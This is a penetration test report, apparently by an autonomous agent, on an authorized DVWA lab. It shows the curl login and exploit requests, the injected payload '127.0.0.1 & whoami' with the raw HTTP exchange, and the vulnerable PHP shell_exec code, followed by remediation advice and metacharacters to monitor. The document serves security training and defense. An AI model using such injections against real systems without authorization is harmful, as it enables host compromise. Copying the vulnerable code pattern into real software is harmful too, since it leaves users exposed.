# Penetration Test Report — DVWA Command Injection, Security: Low

Date: 2026-08-18
Tester: ultron (autonomous offensive-security agent)
Engagement path: engagements/dvwa/command-injection/low/

## 1. Target & scope

- Target: DVWA (Damn Vulnerable Web Application) on the owner's Windows host
  at http://[REDACTED_INTERNAL_IP]/dvwa/
- Module: Vulnerability: Command Injection — /dvwa/vulnerabilities/exec/
- Security level: low
- Authorization: owner-authorized engagement against the owner's own lab.
- Constraints honored: all attack traffic executed from Kali through the Burp
  proxy at http://[REDACTED_INTERNAL_IP]:8080; screenshots captured under the approved
  browser-evidence exception.

## 2. Summary

At security level LOW, the Command Injection module is critically vulnerable to
operating-system command execution. The `ip` POST parameter is copied directly
into a shell `ping` command and executed with `shell_exec()`. The exact payload
`127.0.0.1 & whoami` caused the application to run an extra Windows command and
return `[REDACTED_HOST\REDACTED_USER]` in the page output.

Plain-English impact:
- a user of the web page can make the server run extra commands
- this is not just a validation problem; it is direct code execution on the host
- an attacker could use this to inspect the machine, read accessible files, and
  continue toward deeper compromise

Overall severity: CRITICAL

## 3. Step-by-step narrative

### Phase 0 — Pre-flight
- Kali MCP health check: healthy
- Burp MCP reachable
- Burp proxy path verified with a canary request recorded in proxy history
- Note: Kali health still reported dirb/gobuster/nikto/nmap unavailable, but
  curl-based web testing was sufficient for this engagement

### Phase 1 — Authentication and setup
The tester authenticated to DVWA as `admin/password` through the Burp proxy,
then set the DVWA security level to `low`.

Representative login flow:

```bash
TOKEN=$(curl -sS -x http://[REDACTED_INTERNAL_IP]:8080 -c dvwa_cmdi_low.jar \
  http://[REDACTED_INTERNAL_IP]/dvwa/login.php | grep -oP "user_token' value='\K[a-f0-9]+")

curl -sS -x http://[REDACTED_INTERNAL_IP]:8080 -b dvwa_cmdi_low.jar -c dvwa_cmdi_low.jar -X POST \
  http://[REDACTED_INTERNAL_IP]/dvwa/login.php \
  --data-urlencode "username=admin" \
  --data-urlencode "password=password" \
  --data-urlencode "Login=Login" \
  --data-urlencode "user_token=$TOKEN"
```

### Phase 2 — Recon and baseline
The page presents a form asking for an IP address to ping. A normal request with
`ip=127.0.0.1` returned expected Windows ping output.

### Phase 3 — Exploitation
The tester entered the exact payload:

`127.0.0.1 & whoami`

Because the application passes the whole string to the Windows shell, the `&`
character runs a second command after the ping. The response contained both the
ping output and the result of `whoami`.

Successful request:

```bash
curl -sS -i -x http://[REDACTED_INTERNAL_IP]:8080 -b dvwa_cmdi_low.jar -X POST \
  http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/exec/ \
  --data-urlencode "ip=127.0.0.1 & whoami" \
  --data-urlencode "Submit=Submit"
```

Successful result:
- HTTP/1.1 200 OK
- response `<pre>` block contained normal ping output plus:
  `[REDACTED_HOST\REDACTED_USER]`

## 4. Exploitation evidence

Payload staged in the form:

![Low command injection payload in the IP field](evidence/2026-08-18_F-002_payload_form.png)

Rendered result showing command execution:

![Low command injection result showing whoami output](evidence/2026-08-18_F-002_result.png)

Verbatim proving exchange:

HTTP Request
```http
POST /dvwa/vulnerabilities/exec/ HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=[REDACTED]; security=low
Content-Length: 37

ip=127.0.0.1+%26+whoami&Submit=Submit
```

HTTP Response
```http
HTTP/1.1 200 OK
Date: Tue, 18 Aug 2026 08:07:47 GMT
Server: Apache/2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.2.12
X-Powered-By: PHP/8.2.12
Content-Type: text/html;charset=utf-8

...
<pre>[REDACTED_HOST\REDACTED_USER]
</pre>
```

Why this proves the finding:
- `whoami` is not part of a normal ping request
- the response shows the Windows account identity, proving the server executed an injected OS command

Additional evidence:
- Burp proxy history contains the full proxied request/response pair
- findings log: [findings.md](findings.md)

## 5. Vulnerabilities found

### F-002 — OS command injection in `ip` (CRITICAL)

Vulnerable code:

```php
if( isset( $_POST[ 'Submit' ]  ) ) {
    $target = $_REQUEST[ 'ip' ];
    if( stristr( php_uname( 's' ), 'Windows NT' ) ) {
        $cmd = shell_exec( 'ping  ' . $target );
    }
    else {
        $cmd = shell_exec( 'ping  -c 4 ' . $target );
    }
    $html .= "<pre>{$cmd}</pre>";
}
```

Why it is vulnerable:
The application concatenates raw user input into a shell command and executes it.
On Windows, the `&` character acts as a command separator, so an attacker can
append a second command such as `whoami`.

File/path reference:
- `D:\xampp\htdocs\dvwa\vulnerabilities\exec\source\low.php`

Impact:
- remote code execution in the web-server context
- host and account enumeration
- potential file access and follow-on compromise

## 6. Objective / outcome

Confirmed outcome:
- command injection achieved at security level low
- exact working payload: `127.0.0.1 & whoami`
- observed command output: `[REDACTED_HOST\REDACTED_USER]`

## 7. Remediation

1. Remove shell invocation for user-controlled input.
   - Do not build commands like `ping ` + user input.
2. Use safe APIs instead of shell commands.
   - If the feature must validate reachability, use a library or controlled backend logic.
3. If an external command is absolutely required:
   - enforce a strict allowlist for valid IP addresses/hostnames
   - reject shell metacharacters completely
   - use an execution method that does not invoke a shell parser
4. Run the web server with the least privileges possible.
   - this does not fix the bug, but reduces the damage if a bug remains
5. Add monitoring for suspicious payloads.
   - examples: `&`, `|`, `&&`, `;`, backticks, unexpected command words

## 8. Evidence index

- [findings.md](findings.md)
- [evidence/2026-08-18_F-002_payload_form.png](evidence/2026-08-18_F-002_payload_form.png)
- [evidence/2026-08-18_F-002_result.png](evidence/2026-08-18_F-002_result.png)

## 9. Conclusion

The low-level DVWA command-injection lab is directly exploitable. The attack is
simple, repeatable, and leads to OS command execution with minimal effort. This
is a textbook case of why user input must never be passed into shell commands.
